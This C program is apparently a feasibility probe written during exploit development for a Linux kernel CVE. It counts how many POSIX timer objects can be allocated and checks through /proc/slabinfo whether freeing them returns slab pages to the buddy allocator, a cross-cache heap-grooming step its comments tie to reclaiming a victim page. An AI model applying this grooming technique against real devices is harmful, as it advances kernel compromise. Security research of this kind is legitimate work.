/*
 * Two measurements that decide whether CVE-2026-98260's slab choreography is
 * "not achieved yet" or "impossible on this device".
 *
 *  1. how many simultaneously-live SIGEV_NONE k_itimer objects can we hold,
 *     and with what errno does timer_create start failing?  (RLIMIT_SIGPENDING
 *     only applies if a sigqueue is allocated, which SIGEV_NONE should skip --
 *     so the 5908 number may be irrelevant and I should not have assumed it.)
 *
 *  2. when we free all of them, does SLUB actually discard the empty slabs?
 *     That is the step that hands the victim's page back to the buddy
 *     allocator, and without it no user page can ever cover it.
 *     Criterion: /proc/slabinfo "posix_timers_cache ... slabdata" must fall.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

__attribute__((used, aligned(64))) static __thread volatile char g_tls_pad[64];

#define MAXT 12000

static timer_t g_t[MAXT];

static void slabinfo(const char *tag)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[512];

	while (f && fgets(line, sizeof(line), f)) {
		if (strncmp(line, "posix_timers_cache", 18))
			continue;
		/* name active num objsize obj/slab pages/slab : ... slabdata a b c */
		printf("[t] %-10s %s", tag, line);
		break;
	}
	if (f)
		fclose(f);
}

int main(int argc, char **argv)
{
	struct rlimit rl;
	int want = argc > 1 ? atoi(argv[1]) : 6000;
	int made = 0, fail_errno = 0;

	setvbuf(stdout, NULL, _IONBF, 0);
	if (!getrlimit(RLIMIT_SIGPENDING, &rl))
		printf("[t] RLIMIT_SIGPENDING soft=%llu hard=%llu\n",
		       (unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);
	if (!getrlimit(RLIMIT_NPROC, &rl))
		printf("[t] RLIMIT_NPROC      soft=%llu\n", (unsigned long long)rl.rlim_cur);

	slabinfo("before");

	for (int i = 0; i < want && i < MAXT; i++) {
		struct sigevent sev;

		memset(&sev, 0, sizeof(sev));
		sev.sigev_notify = SIGEV_NONE;
		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &g_t[made])) {
			fail_errno = errno;
			break;
		}
		made++;
	}
	printf("[t] created=%d errno=%d (%s)\n", made, fail_errno,
	       fail_errno ? strerror(fail_errno) : "-");
	slabinfo("live");

	for (int i = 0; i < made; i++)
		timer_delete(g_t[i]);

	/* SLUB discards an empty slab only when the node's partial list is longer
	 * than min_partial, and RCU-delayed frees land a little later, so give it
	 * a moment before reading the counters back. */
	sleep(2);
	slabinfo("freed");
	printf("[t] VERDICT: live=%d, freed=%d; compare slabdata before vs freed\n",
	       made, made);
	return 0;
}
